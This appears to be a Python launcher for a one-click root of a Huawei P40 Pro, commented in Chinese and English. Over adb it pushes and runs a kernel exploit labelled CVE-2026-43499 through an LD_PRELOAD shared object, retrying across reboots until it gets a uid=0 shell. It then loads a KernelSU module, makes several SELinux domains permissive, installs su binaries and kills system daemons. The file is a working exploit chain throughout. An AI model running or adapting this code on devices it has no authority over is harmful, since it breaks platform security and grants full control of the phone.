# -*- coding: utf-8 -*-
# P40-ELS-AN00 one-click root + KSU LKM — Python equivalent of root.bat
# 用法: python root.py [rounds=轮数(默认3)] [force 或 force=1] [ksu 或 ksu=1 加载ksu模块]
import os
import random
import subprocess
import sys
import time

params = {}
flags = set()
for arg in sys.argv[1:]:
    if '=' in arg:
        key, value = arg.split('=', 1)  # 只分割第一个等号，防止值里也有等号
        params[key] = value
    elif arg:
        flags.add(arg)  # 兼容 root.bat 的裸 "force" / "ksu"

ROUNDS = int(params['rounds']) if 'rounds' in params else 3
forcere = 1 if ('force' in params or 'force' in flags) else 0
ifksu = 0 if ('ksu' not in params and 'ksu' not in flags) else 1
POST_INS_ROUTE = os.environ.get("POST_INS_ROUTE", "1").strip()
if POST_INS_ROUTE not in ("0", "1"):
    POST_INS_ROUTE = "1"

print(f" rounds {ROUNDS} and forcere {forcere} ifksu {ifksu}")

ADB = "adb"
HERE = os.path.dirname(os.path.abspath(__file__))
PKG = os.path.normpath(os.path.join(HERE, ".."))
RDIR = "/data/local/tmp"
KSUDIR = RDIR + "/ksu" # 不能在windows下用 os.path.join(RDIR, "ksu")  必须遵守该路径，否则ksu加载器无法定位
SETTLE = 45
LOGDIR = os.path.join(HERE, "logs")

ENVSTR = ("LD_PRELOAD=%s/cve.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 "
          "SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=8 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 "
          "NO_KEEPER=1 /system/bin/true") % RDIR

MGRUID = ""
MGRPKG = ""
KSUENV = ""

if not os.path.isdir(LOGDIR):
    os.makedirs(LOGDIR)
LOG = os.path.join(LOGDIR, "p40root_%d%d.log" % (random.randint(0, 32767),
                                                random.randint(0, 32767)))


def say(msg):
    print(msg)
    with open(LOG, "a", encoding="utf-8", errors="replace") as f:
        f.write(msg + "\n")


def _run(argv, log=False):
    try:
        cp = subprocess.run(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                            text=True, errors="replace")
    except FileNotFoundError:
        say("  [!] 找不到 adb: %s" % ADB)
        sys.exit(2)
    out = cp.stdout or ""
    if log:
        with open(LOG, "a", encoding="utf-8", errors="replace") as f:
            f.write(out)
    return out


def adb(args, log=False):
    return _run([ADB] + list(args), log=log)


def shell(cmd, log=False):
    return adb(["shell", cmd], log=log)


def push(src, dst):
    return adb(["push", src, dst], log=True)


def mgr_uid_from(out):
    for line in out.splitlines():
        parts = line.split(":")
        if len(parts) >= 3:
            return parts[2].strip().replace(" ", "")
    return ""


def done():
    say("")
    say('  root 通道: %s shell %s/hu -c "命令"' % (ADB, RDIR))
    say("  临时 root：完整重启设备会失效；soft-reboot 后等待开机完成再打开管理器")
    sys.exit(0)


def ksu_post():
    say("")
    say("===== KSU 加载结果 / ELS userland / 权限与 su 验证 =====")
    out = shell("grep kernelsu /proc/modules")
    if "kernelsu" not in out:
        say("  [!] /proc/modules 无 kernelsu：LOAD_KSU 未加载成功（看 exp.log 的 ksu: 行 / dmesg）")
        return
    say("  [OK] kernelsu 模块已 Live")

    # ELS late-load userland: ksud wrapper + official ksud.real + su_fdchan.
    # The wrapper opens /dev/ksu_hbn and passes [ksu_driver] to ksud.real;
    # --self-check / post-fs-data / services / soft-reboot therefore work even
    # though late-load skipped ksu_ksud_init().
    ksud = os.path.join(PKG, "bin", "ksu", "ksud")
    ksud_real = os.path.join(PKG, "bin", "ksu", "ksud.real")
    su_fdchan = os.path.join(PKG, "bin", "ksu", "su_fdchan")
    if os.path.isfile(ksud) and os.path.isfile(ksud_real) and os.path.isfile(su_fdchan):
        # Manager's own ksud install rewrites /data/adb/ksud; stop it while we
        # install the ELS layout, then request soft-reboot (which runs module
        # post-fs-data/services and restarts zygote for ZygiskNext).
        if MGRPKG:
            shell("am force-stop %s" % MGRPKG, log=True)
        fix_perms = os.path.join(PKG, "bin", "ksu", "fix_perms.sh")
        push(ksud, KSUDIR + "/ksud")
        push(ksud_real, KSUDIR + "/ksud.real")
        push(su_fdchan, KSUDIR + "/su_fdchan")
        if os.path.isfile(fix_perms):
            push(fix_perms, KSUDIR + "/fix_perms.sh")
        shell("chmod 755 %s/ksud %s/ksud.real %s/su_fdchan" % (KSUDIR, KSUDIR, KSUDIR), log=True)
        out = shell(
            "%s/hu -c 'mkdir -p /data/adb/ksu/bin; "
            "rm -f /data/adb/ksud /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real "
            "/data/adb/su /data/adb/ksu/bin/su_fdchan /data/adb/ksu/bin/ksuinit; "
            "cp %s/ksud /data/adb/ksu/bin/ksud; "
            "cp %s/ksud.real /data/adb/ksu/bin/ksud.real; "
            "cp %s/su_fdchan /data/adb/su; "
            "cp %s/su_fdchan /data/adb/ksu/bin/su_fdchan; "
            "chmod 0711 /data/adb; chmod 0700 /data/adb/ksu; "
            "chmod 0755 /data/adb/ksu/bin; "
            "chown 0:0 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real "
            "/data/adb/su /data/adb/ksu/bin/su_fdchan; "
            "chmod 755 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real "
            "/data/adb/su /data/adb/ksu/bin/su_fdchan; "
            "chcon u:object_r:system_file:s0 /data/adb/su /data/adb/ksu/bin/su_fdchan "
            "2>/dev/null || true; "
            "chcon u:object_r:ksu_file:s0 /data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real "
            "2>/dev/null || chcon u:object_r:system_file:s0 "
            "/data/adb/ksu/bin/ksud /data/adb/ksu/bin/ksud.real 2>/dev/null || true; "
            "ln -s /data/adb/ksu/bin/ksud /data/adb/ksud; "
            "ln -sf /data/adb/su /data/adb/ksu/bin/su; "
            "ln -sfn /data/adb/ksud /data/adb/ksu/bin/resetprop'"
            % (RDIR, KSUDIR, KSUDIR, KSUDIR, KSUDIR), log=True)
        print(out)
        # chcon must run in the su domain, not the toolbox-domain hu relay;
        # the hu-domain chcon above is best-effort only.
        shell("chmod 644 %s/fix_perms.sh" % KSUDIR, log=True)
        shell("%s/hu -c '/data/adb/ksu/bin/su -c sh %s/fix_perms.sh'"
              % (RDIR, KSUDIR), log=True)
        out = shell("%s/hu -c '/data/adb/ksu/bin/ksud --self-check'" % RDIR, log=True)
        print(out)
        selfcheck_ok = "uapi_version=7" in out
        if not selfcheck_ok:
            say("  [!] ksud self-check 未报告 uapi_version=7；跳过 soft-reboot")
        shell("%s/hu -c 'ls -lZ /data/adb/ksud /data/adb/ksu/bin/ksud "
              "/data/adb/ksu/bin/ksud.real /data/adb/su /data/adb'" % RDIR, log=True)
        out = shell("/data/adb/su -c id", log=True)
        print(out)
        if "uid=0" in out:
            say("  [OK] /data/adb/su 可用")
        else:
            say("  [!] /data/adb/su 验证失败")
        out = shell("su -c id", log=True)
        print(out)
        if "uid=0" in out:
            say("  [OK] su 命令可用（sucompat 重定向）")
        else:
            say("  [!] su 命令不可用（检查 /data/adb 权限、sucompat、allow_shell）")
        out = shell("%s/hu -c '/data/adb/ksu/bin/su 2000 -c id'" % RDIR, log=True)
        print(out)
        if "uid=2000" in out:
            say("  [OK] su 2000 可用（ZygiskNext 导出分享）")
        else:
            say("  [!] su 2000 不可用（ZygiskNext 导出分享会失败）")

        ksuinit = os.path.join(PKG, "bin", "ksu", "ksuinit")
        if os.path.isfile(ksuinit):
            push(ksuinit, KSUDIR + "/ksuinit")
            shell("%s/hu -c 'cp %s/ksuinit /data/adb/ksu/bin/ksuinit; "
                  "chown 0:0 /data/adb/ksu/bin/ksuinit; chmod 755 /data/adb/ksu/bin/ksuinit; "
                  "chcon u:object_r:system_file:s0 /data/adb/ksu/bin/ksuinit 2>/dev/null || true'"
                  % (RDIR, KSUDIR), log=True)
        # ksud/manager may have extracted these; keep the ELS executable modes.
        shell("%s/hu -c 'for f in /data/adb/ksu/bin/busybox /data/adb/ksu/bin/bootctl; "
              "do if [ -f \"$f\" ]; then chown 0:0 \"$f\"; chmod 755 \"$f\"; "
              "chcon u:object_r:system_file:s0 \"$f\" 2>/dev/null || true; fi; done'"
              % RDIR, log=True)
        shell("%s/hu -c '/data/adb/ksu/bin/su -c sh %s/fix_perms.sh'"
              % (RDIR, KSUDIR), log=True)
        # ELS root_setup removes stale LSPosed/Vector daemon state and kills
        # lspd before the soft reboot; otherwise the next boot can be slow or
        # the parasitic manager can fail to open.
        shell("/data/adb/su -c 'rm -rf /data/adb/lspd; "
              "for p in $(pidof lspd); do kill -9 $p; done'", log=True)

        # ELS equivalent: soft-reboot runs post-fs-data/services/boot-completed
        # itself, then restarts zygote so ZygiskNext can attach.
        # Point /dev/.dd_done at an allowlisted fd before the soft reboot
        # (ELS zygote fd-inheritance workaround).
        if selfcheck_ok:
            shell("%s/hu -c 'rm -f /dev/.dd_done; ln -s /dev/null /dev/.dd_done'"
                  % RDIR, log=True)
            # Match Magisk setup.sh exactly: launch su from the normal adb
            # shell context (not from the exploit hu relay/cgroup), then run
            # ksud soft-reboot in that su/system_server process.
            out = shell("/data/adb/su -c '/data/adb/ksu/bin/ksud soft-reboot'", log=True)
            print(out)
            say("  [i] 已请求 ksud soft-reboot（内部执行 post-fs-data/services）")
            say("      等待 Android 软重启完成后打开管理器；ZygiskNext 服务应已拉起")
        else:
            say("  [!] self-check 失败，未执行 soft-reboot；先排查 ksud wrapper/设备节点")
        return
    else:
        say("  [!] 缺少 bin/ksu/ksud、ksud.real 或 su_fdchan（ELS userland 未安装）")


def main():
    global MGRUID, MGRPKG, KSUENV
    with open(LOG, "w", encoding="utf-8", errors="replace") as f:
        f.write("[p40root] %s\n" % time.strftime("%Y-%m-%d %H:%M:%S"))
    say("============================================================")
    say("   P40 Pro (ELS-AN00) 一键 root  CVE-2026-43499")
    say("   重启重试轮数: %d   日志: %s" % (ROUNDS, LOG))
    say("   POST_INS_ROUTE=%s（insmod 后 hu 是否自动路由到模块 su）" % POST_INS_ROUTE)
    say("============================================================")

    # 阶段0：已有 root 就跳过
    push(os.path.join(PKG, "bin", "hu"), RDIR + "/hu")
    shell("chmod 755 %s/hu" % RDIR, log=True)
    out = shell("%s/hu -c id" % RDIR)
    if "uid=0" in out and forcere == 0:
        say("  [i] 检测到 root 通道仍活着，跳过提权")
        done()

    n = 0
    while True:
        n += 1
        if n > ROUNDS:
            say("")
            say("  [X] %d 轮全部失败。请设备冷却后再运行一次。" % ROUNDS)
            sys.exit(1)
        say("")
        say("===== 第 %d/%d 轮：重启设备 =====" % (n, ROUNDS))
        adb(["reboot"], log=True)
        time.sleep(25)

        # 等待 boot 完成
        booted = False
        for _ in range(60):
            if "1" in shell("getprop sys.boot_completed"):
                booted = True
                break
            time.sleep(3)
        if not booted:
            say("  [!] 等待开机超时，重试")
            continue
        say("  设备已开机，等待 %d 秒稳定..." % SETTLE)
        time.sleep(SETTLE)
        if (n+1) % 6 == 0:
            say("  设备失败多次，间隔3分钟再试")
            time.sleep(180 - SETTLE)

        # 阶段1：推文件
        say("  推送文件...")
        push(os.path.join(PKG, "bin", "cve-2026-43499"), RDIR + "/cve.so")
        push(os.path.join(PKG, "bin", "cve-exp64"), RDIR + "/exp64")
        push(os.path.join(PKG, "bin", "hu"), RDIR + "/hu")
        shell("chmod 755 %s/cve.so %s/exp64 %s/hu" % (RDIR, RDIR, RDIR), log=True)

        # KSU：推模块 + 检测管理器（KernelSU 优先，其次 BakaSU）
        if ifksu:
            shell("mkdir -p %s" % KSUDIR, log=True)
            ksu_ko = os.path.join(PKG, "bin", "ksu", "ksu.ko")
            if not os.path.isfile(ksu_ko):
                say("  [!] 缺少 %s（LOAD_KSU 将失败）" % ksu_ko)
            else:
                push(ksu_ko, KSUDIR + "/ksu.ko")
            ksu_run = os.path.join(PKG, "bin", "ksu", "ksu_load_run")
            if not os.path.isfile(ksu_run):
                say("  [!] 缺少 %s（relay 加载将失败）" % ksu_run)
            else:
                push(ksu_run, KSUDIR + "/ksu_load_run")
                shell("chmod 755 %s/ksu_load_run" % KSUDIR, log=True)
            # POST_INS_ROUTE first post-insmod hu command may run before
            # /data/adb/su exists; stage the module su binary in tmp.
            su_stage = os.path.join(PKG, "bin", "ksu", "su_fdchan")
            if os.path.isfile(su_stage):
                push(su_stage, KSUDIR + "/su_fdchan")
                shell("chmod 755 %s/su_fdchan" % KSUDIR, log=True)
            out = shell("cmd package list packages -U | grep me.weishu.kernelsu")
            MGRUID = mgr_uid_from(out)
            MGRPKG = "me.weishu.kernelsu"
            if MGRUID == "":
                out = shell("cmd package list packages -U | grep resukisu")
                MGRUID = mgr_uid_from(out)
                MGRPKG = "com.resukisu.resukisu"
            if MGRUID == "":
                say("  [!] 未找到 KernelSU/BakaSU 管理器：模块仍会加载，但 manager_uid=0")
            else:
                say("  KSU manager: %s uid=%s" % (MGRPKG, MGRUID))
            KSUENV = ("LOAD_KSU=1 KSU_MANAGER_UID=%s KSU_KO=%s/ksu.ko "
                      "KSU_ALLOW_SHELL=1 KSU_FAKE_POLICY=1 KSU_BITMAP_ENABLED=1 "
                      "KSU_PERMISSIVE_DOMAINS=u:r:init:s0,u:r:toolbox:s0,u:r:zygote:s0,"
                      "u:r:system_server:s0,u:r:shell:s0,u:r:dex2oat:s0,u:r:installd:s0 "
                      "KSU_SU_DOMAIN=auto KSU_SU_PATH=/data/adb/su "
                      "KSU_SU_REDIRECT_PATH=/data/adb/su KSU_SR_STAT_REDIRECT=1 "
                      "POST_INS_ROUTE=%s"
                      % (MGRUID, KSUDIR, POST_INS_ROUTE))

        # 阶段2：清理并运行
        say("  运行 exploit（约 30~120 秒）...")
        shell("rm -f %s/exp.log %s/.cve_miscfops_poison" % (RDIR, RDIR), log=True)
        # KSU 环境变量插到原 ENVSTR 末尾的 /system/bin/true 之前（原有枚举参数不变）
        ksu_runenv = ENVSTR.replace(" /system/bin/true", "")
        run_cmd = "cd %s && %s %s /system/bin/true" % (RDIR, ksu_runenv, KSUENV)
        out = shell(run_cmd)
        with open(os.path.join(LOGDIR, "p40_run.txt"), "w", encoding="utf-8",
                  errors="replace") as f:
            f.write(out)
        if "checkroot_ref cleared" in out:
            say("  [OK] checkroot_ref (SETIDS) 已清零并回读校验")
        else:
            say("  [!] 未见 checkroot_ref cleared（ELS SETIDS 治理未确认；KSU 加载可能被拦截）")

        # 阶段3：判定
        out = shell("grep -E 'redirect live|root=1|exploit completed' %s/exp.log" % RDIR)
        if "redirect live" not in out:
            say("  [-] 本轮 CFI 未落地（日志见 %s）" % LOG)
            shell("grep -E 'ENOTTY|left patched|misc_fops mismatch' %s/exp.log" % RDIR, log=True)
            continue

        out = shell("%s/hu -c id" % RDIR)
        if "uid=0" not in out:
            say("  [!] 提权成功但 hu 暂时连不上，重启重试")
            continue

        say("")
        say("  [OK] 提权成功！")
        print(out)
        print(shell('%s/hu -c "grep CapEff /proc/self/status"' % RDIR))
        out = shell("%s/hu -c 'cat /proc/self/attr/current'" % RDIR, log=True)
        say("  hu route context: %s" % out.strip())
        if ifksu:
            ksu_post()
        done()


if __name__ == "__main__":
    main()
